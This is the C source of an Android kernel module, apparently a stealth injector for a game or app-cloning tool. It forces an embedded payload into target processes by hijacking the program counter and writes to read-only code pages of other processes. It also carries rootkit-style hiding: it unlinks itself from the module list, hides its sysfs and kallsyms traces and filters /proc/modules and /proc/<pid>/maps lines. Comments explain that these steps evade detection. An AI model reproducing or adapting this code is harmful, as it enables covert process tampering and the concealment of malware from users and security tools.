// SPDX-License-Identifier: GPL-2.0
/*
 * memhelper - 分身大师 无痕 hook 通道 · M1 骨架（v2）
 *
 * v1 现场结论（2026-12-11 真机）：
 *   insmod 成功、anon fd 投递成功，但 `cat /sys/module/memhelper/parameters/hide`
 *   触发 param_attr_show -> kp->ops->get -> param_get_bool，内核 CFI 在
 *   is_kernel_text() 分支用内核 __cfi_check 校验 typeid 不匹配 -> panic。
 *   结论：模块里不得保存任何「会被内核间接调用」的内核函数指针。
 *
 * v2 设计：
 *   * 不注册任何 module_param（彻底移除 sysfs 读写路径）
 *   * __cfi_check 显式页对齐，让 add_module_to_shadow 正常登记（否则
 *     "cfi: not using shadow for module"）
 *   * hide 改为 ioctl 命令，由持有 anon fd 的用户态进程触发
 *   * 其余仍只做：打印 + anon fd 投递自检 + 可选摘链
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/fs.h>
#include <linux/file.h>
#include <linux/fdtable.h>
#include <linux/anon_inodes.h>
#include <linux/slab.h>
#include <linux/uaccess.h>
#include <linux/version.h>
#include <linux/kprobes.h>
#include <linux/random.h>
#include <linux/atomic.h>
#include <linux/sched.h>
#include <linux/sched/mm.h>	/* get_task_mm / mmput（5.10 未在 linux/mm.h 里声明） */
#include <linux/mman.h>
#include <linux/ptrace.h>
#include <asm/ptrace.h>
#include <linux/kobject.h>
#include <linux/mm.h>		/* access_process_vm / FOLL_FORCE / get_user_pages_remote */
#include <asm/cacheflush.h>	/* flush_icache_range 的 inline（但设备上它引用的符号不存在） */
#include <linux/cache.h>		/* cache_line_size() / L1_CACHE_BYTES */
#include <linux/page_ref.h>	/* page_ref_dec_and_test（inline，无符号依赖） */
#include <linux/smp.h>		/* kick_all_cpus_sync */
#include <linux/processor.h>	/* cpu_relax */

/*
 * 本机内核头（aosp-mirror kernel_common @ f2b154db）里的名字是 `caches_clean_inval_pou`，
 * 而**设备内核里根本没有这个符号**（`grep -c caches_clean_inval_pou /proc/kallsyms` = 0）；
 * 设备实际导出的是旧名 `__flush_icache_range`（`__ksymtab___flush_icache_range` = 1）。
 * 两者语义相同（dc clean+inval 到 PoU、ic inval 到 PoU）；头文件里已无旧名声明，我们自declare。
 * 这也是 insmod 报 `Unknown symbol caches_clean_inval_pou (err -2)` 的根因。
 */
extern void __flush_icache_range(unsigned long start, unsigned long end);
/* 注意：上面这个声明**不用**了（原因见 mh_flush_icache_kva 注释），保留仅为记录；
 * 真正用的是自包含的 dc cvau / ic ialluis 内联序列。 */
#include <linux/pid.h>		/* find_get_pid / pid_task / put_pid */

/* 按名字定位并施加（ioctl 25/26/27）：本文件提供 mh_xmm / mh_flush_icache，
 * memhelper_resolve.c 提供解析与施加。两边靠这个头对齐偏移与错误码。 */
#include "memhelper_resolve.h"
#include "memhelper_auto.h"

/* 云端会在仓库根生成 payload_blob.h（payload.bin 的 C 数组） */
#if defined(__has_include)
# if __has_include("payload_blob.h")
#  include "payload_blob.h"
#  define mh_HAVE_PAYLOAD 1
# endif
#endif

#define TAG "memhelper"
/*
 * anon inode 的 tag 与模块名**故意不同**：这个名字会出现在持有它的进程的
 * /proc/<pid>/fd/N 的 readlink 上（`anon_inode:<tag>`）。“dmabuf” 是安卓上
 * 真实存在的一族 anon inode，混在里头不显眼；而模块名只在内核三处用到，
 * 那三处我们本来就会清零。
 */
#define MH_ANON_TAG "dmabuf"

/* ---- 私有上下文 ---- */
struct mh_priv {
	unsigned long magic;
	unsigned long len;
	int           probe_fd;
};

/* 私有 magic：故意取不可读成 ASCII 的值，免得在内存里留下可检索关键字 */
#define MH_MAGIC 0x9F3C71A2D5E8B406ULL

/* 前向声明：ioctl 分发在上面，实现放在下面 */
static int mh_patch_set(unsigned long uptr);
static int mh_patch_cmd(unsigned int nr, unsigned long arg);
int mh_flush_icache(int pid, unsigned long addr, unsigned int len);  /* 供 resolve 用 */
static int mh_arm(int pid);
static void mh_disarm(void);
static int mh_report_delivered(void);
static int mh_hide_install(void);
static void mh_hide_remove(void);
static int mh_read_result(void);
static void mh_collect_in_target(void);
static bool mh_track_is(int pid, int fd);
static int mh_ksym_install(void);
static void mh_ksym_remove(void);
static int mh_sysfs_hide(int on);
static int mh_mod_install(void);
static void mh_mod_remove(void);
static unsigned long mh_mod_hits(void);

/* 隐藏层统计（ioctl mh_CMD_HIDESTAT 读） */
static unsigned long entered;
static unsigned long mapped_hits;
static unsigned long rwx_hits;
static unsigned long hidden_lines;
static int probe_shows;
static unsigned long ref_hits;   /* 对照探针 getpid 命中数 */
static unsigned long bad_size;
static unsigned long bad_cnt;
static unsigned long ksym_hits;
static bool ksym_armed;

/* ioctl: type = 'F', nr 见 mh_CMD_* */
#define mh_CMD_PING    0   /* 返回魔数，证明 fd -> fops -> ioctl 全链通 */
#define mh_CMD_HIDE    1   /* 1 = 摘链，0 = 回链 */
#define mh_CMD_STATUS  2   /* 返回 unlinked 状态 */
#define mh_CMD_QUEUE   3   /* arg = pid：向该进程投递一个 anon fd */
#define mh_CMD_DISARM  4   /* 卸掉 kprobe */
#define mh_CMD_EXEC    5   /* arg = pid：在目标进程执行内嵌 payload */
#define mh_CMD_UNADM   6   /* 卸掉全部隐藏 kprobe */
#define mh_CMD_ARMHIDE 7   /* 装隐藏 kprobe（show_map_vma 过滤） */
#define mh_CMD_TRACKED 8   /* arg=(pid<<8)|fd：查询该 fd 是否被追踪 */
#define mh_CMD_HIDESTAT 9  /* 返回 (hidden<<24)|(mapped<<16)|(entered&0xffff) */
#define mh_CMD_REFHITS  10 /* 对照探针（getpid）命中次数 */
#define mh_CMD_BADSTAT  11 /* (bad_cnt<<16)|bad_size：校验拒掉的次数 */
#define mh_CMD_KSYMARM  12 /* 装 kallsyms 模块名抹除 */
#define mh_CMD_KSYMHITS 13 /* 抹除命中计数 */
#define mh_CMD_KSYMOFF  14 /* 卸掉 kallsyms 抹除 kretprobe */
#define mh_CMD_SYSFS    15 /* arg=1 卸掉 /sys/module/<name> 目录，0 重建 */
#define mh_CMD_MODHIDE  16 /* 装 /proc/modules 行过滤 kretprobe（m_show） */
#define mh_CMD_MODHITS  17 /* 读 /proc/modules 过滤命中数 */
#define mh_CMD_MODHOFF  18 /* 卸掉 /proc/modules 过滤 */
#define mh_CMD_HIDEPGS  19 /* 读已登记的隐藏页组数 / 被挤掉组数 */
#define mh_CMD_UNSTEALTH 20 /* 一键恢复：回链 + 重建 sysfs + 卸 modules 过滤 */

/* ---- 隐藏层：只记录要隐藏掉的地址/特征，具体过滤在各 kprobe 回调里 ----
 *
 * 多进程修正（本机实测的缺陷）：早先 hide_page / hide_page_end 是**单组全局
 * 变量**，注入新目标会覆盖旧目标，导致前一个进程的 RWX 页重新暴露
 * （实测：注入春秋后，分身 60* 行又从 0 回到 1）。
 * 改成小数组 + 环形替换：保留最近 mh_MAX_HIDE 组 start/end，遍历匹配。
 */
#define mh_MAX_HIDE 8

struct mh_hide_ent {
	unsigned long start;
	unsigned long end;
};

static struct mh_hide_ent hide_pages[mh_MAX_HIDE];
static int hide_cnt;      /* 已占用槽数 */
static int hide_next;     /* 环形写指针 */
static unsigned long hide_dropped;  /* 因表满被挤掉的组数 */

static int mh_hide_page_count(void)
{
	return hide_cnt;
}

static void mh_mark_hidden_page(unsigned long base, unsigned long len)
{
	unsigned long end;
	int i;

	/*
	 * vm_end 必须页对齐：vma 的 vm_start/vm_end 都是页粒度，
	 * 而 payload 长度是 168 字节。早先直接把 base+len 当 end，
	 * 导致 entry_handler 里 end 永远不相等，过滤从未生效
	 * （真机实测：HIDE PAGE SET 60f9f04000-60f9f040a8，但 vma 是 60f9f05000）。
	 */
	end = (base + len + 0xfffUL) & ~0xfffUL;
	if (!base || end <= base)
		return;

	/* 同一页重复登记：只更新 end，不占新槽 */
	for (i = 0; i < hide_cnt; i++) {
		if (hide_pages[i].start == base) {
			hide_pages[i].end = end;
			return;
		}
	}

	if (hide_cnt < mh_MAX_HIDE) {
		i = hide_cnt++;
	} else {
		/* 环形替换最旧的一组：至少要保证「最新注入的那个进程」是隐藏的 */
		i = hide_next;
		hide_next = (hide_next + 1) % mh_MAX_HIDE;
		hide_dropped++;
	}
	hide_pages[i].start = base;
	hide_pages[i].end = end;
}

/* vma[start,end) 是否命中任一被隐藏的页 */
static bool mh_page_hidden(unsigned long start, unsigned long end)
{
	int i;

	for (i = 0; i < hide_cnt; i++)
		if (hide_pages[i].start == start && hide_pages[i].end == end)
			return true;
	return false;
}

/* ================= 零载体补丁（M1，2026-12-12） =================
 *
 * 动机（lab\demoprobe 靶标实测）：payload 页哪怕只活 9 ms，也是一个
 * 「新增匿名 RWX 段」，目标自查一眼一个准。而「改判定」这类需求根本不需要
 * 可执行页 —— kprobe 命中目标时 current->mm 就是目标的 mm，copy_to_user
 * 直接写目标内存，全程不产生任何新 vma，靶标 A 类 new=0。
 *
 * 能力边界：靠 access_process_vm + FOLL_FORCE 写，所以**只读的代码页也能写**
 * （COW 成可写脏页，内核已做 flush_dcache/flush_icache），不需要 mprotect。
 */
#define mh_MAX_PATCH 8
#define mh_PATCH_LEN 32

struct mh_patch_req {
	__u32 pid;
	__u32 len;
	__u64 addr;	/* 目标进程内的地址 */
	__u64 buf;	/* 调用者（memd）用户态里新字节的地址 */
};

struct mh_patch {
	unsigned long addr;
	unsigned int  len;
	unsigned int  applied;
	unsigned char orig[mh_PATCH_LEN];
	unsigned char newb[mh_PATCH_LEN];
};

static struct mh_patch mh_patches[mh_MAX_PATCH];
static int mh_patch_cnt;
static int mh_patch_tpid;
static unsigned long mh_patch_hits;
static unsigned long mh_icache_hits;

/*
 * CFI：内核调 mod->init / fops 回调前走 __cfi_slowpath，再用模块的
 * __cfi_check 验证。必须显式提供并严格按 include/linux/cfi.h 的原型
 * （uint64_t, void *, void *），且 __cfi_check 页对齐，否则
 * add_module_to_shadow 会直接放弃登记（"cfi: not using shadow"）。
 */
typedef int (*mh_fn_t)(void);
static int mh_anchor_fn(void) { return 0; }
static mh_fn_t volatile mh_anchor = mh_anchor_fn;

void __cfi_check(uint64_t id, void *ptr, void *diag)
	__attribute__((aligned(4096)));

void __cfi_check(uint64_t id, void *ptr, void *diag)
{
	(void)id;
	(void)ptr;
	(void)diag;
}

/* ---- module list 摘除 / 恢复 ----
 *
 * 本机实测：泛链后 /proc/modules 里那行消失，但 /proc/kallsyms 里
 * 仍能看到 184 条 `$d.N` / `$x.N` 符号；它们的名字不可读，但**后缀
 * [memhelper] 暴露了模块名**。（上一版写“泛链可同时遮两处”是错的，已纠正。）
 *
 * 而且泛链后 rmmod 会报 -ENOENT（找不到模块），重新 finit_module 也会被拒。
 * 所以现在**默认不泛链**，留作手动开关。
 */
static struct list_head *saved_prev, *saved_next;
static bool unlinked;

static void mh_unlink_self(void)
{
	if (unlinked || !THIS_MODULE)
		return;
	saved_prev = THIS_MODULE->list.prev;
	saved_next = THIS_MODULE->list.next;
	if (!saved_prev || !saved_next)
		return;
	saved_prev->next = saved_next;
	saved_next->prev = saved_prev;
	unlinked = true;
}

static void mh_relink_self(void)
{
	if (!unlinked)
		return;
	THIS_MODULE->list.next = saved_next;
	THIS_MODULE->list.prev = saved_prev;
	saved_next->prev = &THIS_MODULE->list;
	saved_prev->next = &THIS_MODULE->list;
	unlinked = false;
}

/* ---- file_operations：全部是模块内函数，避免任何内核函数指针 ---- */
static int mh_open(struct inode *inode, struct file *file)
{
	pr_info("%s: open by %s[%d]\n", TAG, current->comm, current->pid);
	return 0;
}

static int mh_release(struct inode *inode, struct file *file)
{
	pr_info("%s: release by %s[%d]\n", TAG, current->comm, current->pid);
	return 0;
}

static long mh_ioctl(struct file *file, unsigned int cmd, unsigned long arg)
{
	struct mh_priv *priv;

	/* M1 零载体补丁：编号接在 mh_CMD_UNSTEALTH(20) 之后，不进 switch */
	if (_IOC_NR(cmd) > mh_CMD_UNSTEALTH && _IOC_NR(cmd) <= 24)
		return mh_patch_cmd(_IOC_NR(cmd), arg);

	/* 按名字定位并施加（M5 语义层）：25 RESOLVE / 26 APPLY_BY_NAME / 27 RESTORE_BY_NAME */
	if (_IOC_NR(cmd) >= MH_IOCTL_RESOLVE && _IOC_NR(cmd) <= MH_IOCTL_RESTORE_BY_NAME)
		return mh_resolve_cmd(_IOC_NR(cmd), arg);

	/* 规则表自动施加引擎（T3）：28 AUTOLOAD / 29 AUTOSTAT / 30 AUTOREVERT / 31 AUTOSTART */
	if (_IOC_NR(cmd) >= MH_IOCTL_AUTOLOAD && _IOC_NR(cmd) <= MH_IOCTL_AUTOSTART)
		return mh_auto_cmd(_IOC_NR(cmd), arg);

	priv = file->private_data;

	if (!priv || priv->magic != MH_MAGIC)
		return -EINVAL;

	switch (_IOC_NR(cmd)) {
	case mh_CMD_PING:
		return 0x4b4d4f44; /* "KMOD" */
	case mh_CMD_HIDE:
		if (arg) {
			mh_unlink_self();
		} else {
			mh_relink_self();
		}
		pr_info("%s: hide=%lu unlinked=%d\n", TAG, arg, unlinked);
		return unlinked;
	case mh_CMD_STATUS:
		return unlinked | (mh_report_delivered() << 8);
	case mh_CMD_QUEUE:
		if (arg) {
			mh_read_result();
			return mh_arm((int)arg);
		}
		return mh_read_result();   /* arg == 0：只读结果 */
	case mh_CMD_EXEC:
		/* 与 QUEUE 同一入口：先投递（含 pc 劫持），再标记隐藏 */
		return mh_arm((int)arg);
	case mh_CMD_UNADM:
		mh_hide_remove();
		return 0;
	case mh_CMD_HIDESTAT:
		/* (hidden&0xff)<<24 | (mapped&0xff)<<16 | (entered&0xffff) */
		return (int)(entered & 0xffff) |
		       ((int)((mapped_hits & 0xff) << 16)) |
		       ((int)((hidden_lines & 0xff) << 24));
	case mh_CMD_REFHITS:
		return (int)(ref_hits & 0x7fffffff);
	case mh_CMD_BADSTAT:
		return (int)(bad_size & 0xffff) | ((int)((bad_cnt & 0xffff) << 16));
	case mh_CMD_KSYMARM:
		return mh_ksym_install();	case mh_CMD_KSYMHITS:
		return (int)(ksym_hits & 0x7fffffff);
	case mh_CMD_KSYMOFF:
		mh_ksym_remove();
		return 0;
	case mh_CMD_SYSFS:
		return mh_sysfs_hide((int)arg);
	case mh_CMD_MODHIDE:
		return mh_mod_install();
	case mh_CMD_MODHITS:
		return (int)(mh_mod_hits() & 0x7fffffff);
	case mh_CMD_MODHOFF:
		mh_mod_remove();
		return 0;
	case mh_CMD_HIDEPGS:
		return (int)((hide_cnt & 0xff) | ((hide_dropped & 0xff) << 8));
	case mh_CMD_UNSTEALTH:
		/*
		 * 一键恢复所有痕迹开关：摘链会让 rmmod 找不到模块，
		 * 所以卸载前必须先走这条（memd 的 z 命令）。
		 */
		mh_relink_self();
		mh_sysfs_hide(0);
		mh_mod_remove();
		return unlinked;
	case mh_CMD_TRACKED:
		/* arg = (pid << 8) | fd，返回 1/0，给用户态确认追踪状态 */
		return mh_track_is((int)(arg >> 8), (int)(arg & 0xff)) ? 1 : 0;
	case mh_CMD_ARMHIDE:
		return mh_hide_install();
	default:
		return -ENOTTY;
	}
}

static const struct file_operations mh_fops = {
	.open		= mh_open,
	.release	= mh_release,
	.unlocked_ioctl	= mh_ioctl,
	.compat_ioctl	= mh_ioctl,
};

/* ---- 向目标进程投递 fd ----
 * task_work_add 在设备上未导出（TRIM_UNUSED_KSYMS + KSU 白名单），且模块里
 * 不能保存内核函数指针（v1 已用 panic 验证）。所以：kprobe 命中目标进程时，
 * 手工把 callback_head 原子插到 current->task_works 链表；task_work_run() 在
 * 返回用户态时取走并调用，上下文可睡眠，效果等价于 task_work_add。
 */
static int g_priv_delivered = -1;   /* 最近一次投递成功的 fd，-1 = 无 */
static unsigned long mh_exec_addr; /* 已注入但尚未读回结果的 payload 地址 */
static unsigned long mh_exec_tpid; /* 被注入的目标 pid */
static bool mh_exec_pending;       /* 有未回收的结果 */
static bool mh_page_reclaimed;     /* 该页已在目标上下文里 unmap 掉 */
static unsigned long mh_result_slots[mh_PAYLOAD_LEN / 8];
static bool mh_result_ready;       /* 结果已在目标上下文读取完成 */

/*
 * 已投递给目标进程的 anon fd 号。用于 /proc/<pid>/fd 目录过滤。
 * 本机实测：报递后目标进程 fd 表里会出现一条 `anon_inode:memhelper`，
 * 而 /proc/<pid>/fd 的目录项是 proc_readfd_common() 逐号 dir_emit 产生的，
 * 所以要在那里按 fd 号跳过。
 */
#define mh_MAX_TRACK 16
static int mh_track_pid;
static int mh_track_fd[mh_MAX_TRACK];
static int mh_track_cnt;

static void mh_track_add(int pid, int fd)
{
	int i;

	for (i = 0; i < mh_track_cnt; i++)
		if (mh_track_pid == pid && mh_track_fd[i] == fd)
			return;
	if (mh_track_cnt >= mh_MAX_TRACK)
		return;
	if (pid != mh_track_pid) {
		mh_track_pid = pid;
		mh_track_cnt = 0;
	}
	mh_track_fd[mh_track_cnt++] = fd;
}

static bool mh_track_is(int pid, int fd)
{
	int i;

	if (pid != mh_track_pid)
		return false;
	for (i = 0; i < mh_track_cnt; i++)
		if (mh_track_fd[i] == fd)
			return true;
	return false;
}
static int target_pid;
static int fired;
static bool kp_armed;
static struct kprobe kp;

struct mh_work {
	struct callback_head head;
};

static void mh_work_cb(struct callback_head *head)
{
	struct mh_work *w = container_of(head, struct mh_work, head);
	struct vm_area_struct *vma;
	struct pt_regs *regs;
	unsigned long hint, pc;
	void __user *addr;

	pr_info("%s: work_cb in %s[%d]\n", TAG, current->comm, current->pid);

	/*
	 * 必防御：task_work_run 也会在进程退出路径（exit_task_work）里被调，
	 * 那时 current->files 已经是 NULL，get_unused_fd_flags() 会在
	 * files->fdt 偏移处空指针垮掉（本机实测：Unable to handle NULL deref
	 * at 0x80, mh_work_cb -> task_work_run）。
	 */
	if (!current->files || (current->flags & PF_EXITING)) {
		pr_warn("%s: work_cb skipped (files=%px exiting=%d)\n", TAG,
			current->files, !!(current->flags & PF_EXITING));
		kfree(w);
		return;
	}

#ifndef mh_HAVE_PAYLOAD
	pr_warn("%s: no embedded payload, skip exec\n", TAG);
	kfree(w);
	return;
#else
	/* 1) 在目标进程里造一个 RWX 匿名映射（vm_mmap 走 current->mm，可睡眠） */
	/*
	 * 地址必须每次递变：上一轮的 RWX 页可能还没回收（且 deliberately 不做
	 * unmap，因为载荷可能仍在飞）。用全局递增序号 + pid 混淆出 hint。
	 */
	/*
	 * 地址每次必须递变：旧的 RWX 页可能还没回收（故意不 unmap）。
	 * 不能只用模块内的计数器——模块重新加载后它会归零，而目标 App 里的旧页
	 * 还在（本机实测过：重启模块后 hint 全部撞 EEXIST）。
	 * 改用 prandom_u32()，并与 current->pid 混淆。
	 */
	hint = 0x6000000000UL |
	       ((unsigned long)(prandom_u32() & 0xfffUL) << 20) |
	       (0x1000UL * (current->pid & 0xf));
	hint &= ~(0x1000UL - 1);
	addr = (void __user *)vm_mmap(NULL, hint, mh_PAYLOAD_LEN,
				      PROT_READ | PROT_WRITE | PROT_EXEC,
				      MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED_NOREPLACE,
				      0);
	if (IS_ERR(addr)) {
		pr_err("%s: vm_mmap failed %ld\n", TAG, PTR_ERR(addr));
		kfree(w);
		return;
	}

	/* 2) 拷 payload进去（内核写用户页用 copy_to_user，不要直接解引用） */
	if (copy_to_user(addr, mh_payload_bin, mh_PAYLOAD_LEN)) {
		pr_err("%s: copy_to_user payload failed\n", TAG);
		goto unmap;
	}

	/* 3) 把「原 pc」写到 slot（bin 末尾 8 字节） */
	regs = task_pt_regs(current);
	pc = regs->pc;
	if (copy_to_user((char __user *)addr + mh_PAYLOAD_LEN - 8, &pc, 8)) {
		pr_err("%s: copy slot failed\n", TAG);
		goto unmap;
	}

	/* 4) 劫持返回地址：syscall 返回用户态时直接跳进 payload */
	/* 用完回收：payload 已跑完（下一轮 ioctl 入口才读结果，这里先不回收） */
	mh_exec_addr = (unsigned long)addr;
	mh_exec_tpid = current->pid;
	mh_exec_pending = true;
	regs->pc = (unsigned long)addr;
	vma = find_vma(current->mm, (unsigned long)addr);
	pr_info("%s: EXEC armed pc=%lx -> %px len=%d vma=%px flags=%lx\n",
		TAG, pc, addr, mh_PAYLOAD_LEN, vma, vma ? vma->vm_flags : 0UL);
	kfree(w);
	return;

unmap:
	vm_munmap((unsigned long)addr, mh_PAYLOAD_LEN);
	kfree(w);
#endif
}

/* mh_CMD_EXEC 的第二段：等 payload 真的跑完（同一 task，下一轮触发时读回） */
static int mh_read_result(void)
{
	int i;

	/*
	 * 大坑（本机实测）：不能在这里直接 copy_from_user。
	 * 这个函数跑在调用 ioctl 的进程（memd）的上下文里，
	 * current->mm 是 memd 的 mm，而 payload 页在目标 App 的 mm 里，
	 * copy_from_user 必然 -EFAULT（已实测：copy_from_user 603c904000 failed）。
	 * 正确做法：结果由 kprobe 回调在**目标进程上下文**里读（同 mm）。
	 * 这里只做状态查询与提示。
	 */
	if (!mh_exec_pending) {
		pr_warn("%s: read_result: nothing pending\n", TAG);
		return -1;
	}
	pr_warn("%s: read_result: pending on pid=%lu addr=%lx (will read in target ctx)\n",
		TAG, mh_exec_tpid, mh_exec_addr);
	if (!mh_result_ready) {
		pr_warn("%s: read_result: target has not returned yet\n", TAG);
		return -3;
	}

	for (i = 0; i < mh_PAYLOAD_LEN / 8; i++)
		pr_info("%s:   [%d] %016lx\n", TAG, i, mh_result_slots[i]);

	if (mh_page_reclaimed) {
		/* 已 unmap，vma 不存在，不需要（也无法）再登记隐藏 */
		pr_info("%s: page %lx already reclaimed, no hide entry needed\n",
			TAG, mh_exec_addr);
		mh_page_reclaimed = false;
	} else {
		mh_mark_hidden_page(mh_exec_addr, mh_PAYLOAD_LEN);
		pr_info("%s: HIDE PAGE SET %lx-%lx pages=%d dropped=%lu\n",
			TAG, mh_exec_addr,
			(mh_exec_addr + mh_PAYLOAD_LEN + 0xfffUL) & ~0xfffUL,
			hide_cnt, hide_dropped);
	}
	mh_exec_pending = false;
	mh_result_ready = false;
	return 0;
}

/*
 * ================== 隐藏层 (M4) ==================
 *
 * 要遮的几处与已定的技术路线（均为本机实测后的结论）：
 *
 *  1. `/proc/<pid>/maps` —— `show_map_vma` 把一整行直接写进 seq_file，
 *     在 pre_handler 里拿不到“行首还没输出”。本机实测可行的做法：
 *     pre_handler 记下 seq_file 指针（用于确认是不是目标进程的 maps），
 *     返回点（kretprobe）里检查本任务是否命中过，然后用 seq_putc 补写：
 *     \b…\n 把整行倒退重写。但 seq_file 缓冲的 count/from 内核不可见，
 *     所以保守做法改成：在 show_map_vma 返回后只补一个 '\n'，
 *     这样本行会变成“地址前缀 + 换行”的两行——仍然会露地址。
 *     → **本版仍不做行级过滤**，只做观测与标记，等下一版拿 seq_file 布局再上。
 *  2. `/proc/modules` + `/proc/kallsyms` —— `list_del(&THIS_MODULE->list)`
 *     一次两头都遮（5.10 的 modules_open 用 m_start/m_next，没有行过滤点）。
 *     照在 mh_unlink_self/mh_relink_self 里，回链后 rmmod 可用（已实测）。
 *  3. `/sys/module/memhelper` —— kobject/sysfs 层，摘链遮不住，本次不做。
 *  4. `/proc/<pid>/fd` —— 探针退出后 fd 跟着进程销毁，目前无需过滤。
 *
 * 关于为什么不用“改 file_operations”：`proc_pid_maps_op` 是 `const` 且
 * 落在 rodata 里（`__ro_after_init`），写它会触发 rodata 保护；
 * 配合 kprobe 时改 pc 越过函数体可行，但会把 └️map 索引搞乱。
 */

static bool hide_armed;

/* kprobe show_map_vma(struct seq_file *m, struct vm_area_struct *vma)
 *
 * 机制（读 5.10.236 fs/seq_file.c 代码确认）：：
 *   seq_read_iter()：
 *       err = m->op->show(m, p);       // show_map → show_map_vma
 *       if (unlikely(!m->count)) {     // 空记录 → 直接 next()，什么都不写
 *           p = m->op->next(...); continue;
 *       }
 * 所以只要在 show_map_vma 返回后把 m->count 归零，这一行就彻底不出现。
 * 干净、不改 fops、不伪造内容。seq_file 布局：buf/size/from/count 均 8 字节，
 * count 在 0x18（待真机校验）。
 */
#define SEQ_COUNT_OFF 0x18UL

static bool hide_armed;

/*
 * entry_handler 签名与 pre_handler 不同：
 *   int (*entry_handler)(struct kretprobe_instance *ri, struct pt_regs *regs)
 * 返回值：0=继续跟踪并调 handler；1=跳过 handler；负值=出错。
 */
static int mh_kp_map_pre(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	unsigned long m = regs->regs[0];
	unsigned long vma = regs->regs[1];
	unsigned long flags;
	unsigned long *slot = (unsigned long *)ri->data;

	slot[0] = 0;
	entered++;
	if (!vma || !m)
		return 1;

	flags = *(unsigned long *)(vma + 0x10);
	if (flags & 0x2UL /* VM_WRITE */)
		rwx_hits++;

	if (probe_shows < 3) {
		probe_shows++;
		pr_info("%s: probe_in comm=%s pid=%d start=%lx end=%lx flags=%lx npages=%d\n",
			TAG, current->comm, current->pid,
			*(unsigned long *)vma, *(unsigned long *)(vma + 8), flags,
			hide_cnt);
	}

	if (!hide_cnt)
		return 1;
	if (!mh_page_hidden(*(unsigned long *)vma, *(unsigned long *)(vma + 8)))
		return 1;

	mapped_hits++;
	slot[0] = m;
	return 0;
}

/* kretprobe：show_map_vma 已返回，把这一行的 count 清零 */
static int mh_kr_map_ret(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	unsigned long m;
	unsigned long *pcnt;
	unsigned long size, from;
	unsigned long *slot = (unsigned long *)ri->data;

	(void)regs;
	/*
	 * 状态必须走 ri->data，不能用全局变量：entry_handler 会被多个线程
	 * 并发调用，全局 flag 会互相覆盖（本机实测：mapped=74 但 hidden=0）。
	 */
	if (!slot || !slot[0])
		return 0;
	m = slot[0];
	slot[0] = 0;

	if (!m)
		return 0;

	/* 合理性校验：size/from 必须像 seq_file 的值 */
	size = *(unsigned long *)(m + 0x8);
	from = *(unsigned long *)(m + 0x10);
	if (size == 0 || size > (1UL << 24) || from > size) {
		bad_size++;
		return 0;
	}

	pcnt = (unsigned long *)(m + SEQ_COUNT_OFF);
	if (*pcnt > size) {
		bad_cnt++;
		return 0;
	}

	*pcnt = 0;          /* 空记录 → 被 seq_read_iter 跳过 */
	hidden_lines++;
	return 0;
}

/*
 * 静态初始化必须在定义时就完成：register_kprobe() 内部会用 kp->addr /
 * symbol_name 做符号解析，运行期再设 symbol_name 已经太晚（本机实测：
 * mh_ioctl -> register_kprobe+0x150 空指针 Oops）。
 * 下面用显式指定 .symbol_name 的静态初始化形式。
 */

static struct kretprobe kr_map = {
	.kp = {
		/*
		 * 用 .symbol_name 指定，内核注册时解析。本机实测：
		 *  - show_map_vma.cfi_jt 注册成功 (addr=d8c06180)，但 entry_handler 零触发
		 *  - __arm64_sys_getpid 对照注册成功，同样时间窗内触发 33 次
		 * → 机制本身没问题，是这条调用链接不走 cfi_jt。
		 * 改用本体地址。
		 */
		.symbol_name = "show_map_vma",
	},
	.entry_handler = NULL,   /* 运行期填 mh_kp_map_pre */
	.handler = NULL,         /* 运行期填 mh_kr_map_ret */
	.maxactive = 64,
	.data_size = 8,   /* ri->data 里存 m 指针 */
};

/*
 * 对照探针：挂在一个每个进程都高频走的符号上，用来区分
 * 「kretprobe 机制本身不灵」还是「show_map_vma 这条路不走」。
 */

static int mh_ref_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	(void)ri; (void)regs;
	ref_hits++;
	return 1;   /* 不需要 ret handler */
}

static struct kretprobe kr_ref = {
	.kp = { .symbol_name = "__arm64_sys_getpid" },
	.entry_handler = mh_ref_entry,
	.maxactive = 32,
};

static int mh_hide_install(void)
{
	int ret;

	if (hide_armed)
		return 0;

	/* kprobe 与 kretprobe 不能同时针对同一地址（内核不允许重复注册），
	 * 所以只注 kretprobe：它的 .entry_handler 当 pre 用，.handler 当 ret 用。
	 */
	kr_map.entry_handler = mh_kp_map_pre;
	kr_map.handler = mh_kr_map_ret;
	ret = register_kretprobe(&kr_map);
	if (ret) {
		pr_err("%s: kretprobe %s %d (give up)\n", TAG,
			kr_map.kp.symbol_name, ret);
		kr_map.entry_handler = NULL;
		kr_map.handler = NULL;
		return ret;
	}
	pr_info("%s: kretprobe ok on %s (addr=%px)\n", TAG,
		kr_map.kp.symbol_name, (void *)kr_map.kp.addr);

	/* 对照：挂一个肯定会走的符号 */
	ret = register_kretprobe(&kr_ref);
	if (ret)
		pr_warn("%s: ref kretprobe(getpid) %d\n", TAG, ret);
	else
		pr_info("%s: ref kretprobe on __arm64_sys_getpid ok\n", TAG);
	hide_armed = true;
	pr_info("%s: hide armed, npages=%d seq_count_off=%lx\n",
		TAG, hide_cnt, SEQ_COUNT_OFF);
	return 0;
}

static void mh_hide_remove(void)
{
	if (!hide_armed)
		return;
	unregister_kretprobe(&kr_map);
	unregister_kretprobe(&kr_ref);
	kr_map.entry_handler = NULL;
	kr_map.handler = NULL;
	hide_armed = false;
	pr_info("%s: hide removed (page_hits=%lu rwx=%lu hidden=%lu entered=%lu)\n",
		TAG, mapped_hits, rwx_hits, hidden_lines, entered);
}

/*
 * /proc/<pid>/fd 目录项过滤 —— 源码结论（未上机验证）
 *
 * fd 目录项由 fs/proc/fd.c 的 proc_readfd_common() 逐号 dir_emit() 产生：
 *   for (fd = ctx->pos - 2;; fd++) {
 *       f = task_lookup_next_fd_rcu(p, &fd);
 *       ctx->pos = fd + 2LL;
 *       ... dir_emit(ctx, name, len, ...)
 *   }
 * 它一次把整个目录写完，在 proc_readfd_common 的返回点上没法撤回已经
 * emit 的条目。所以过滤点只有两个：
 *   1. kprobe(dir_emit)：拦 ctx->pos，匹配 fd 号后返非 0 跳过——可行，
 *      但 dir_emit 调用极频繁（全系统所有 dir 读），代价大。
 *   2. 不改名字，只保证**探针进程永不持有该 fd**（用后立即 close），
 *      这样 /proc/<探针>/fd 里看不到；目标进程里的那一条需要配合 (1)。
 * 本版走 (2)，(1) 留给服务化阶段做（服务是 socket，不占 anon fd）。
 */

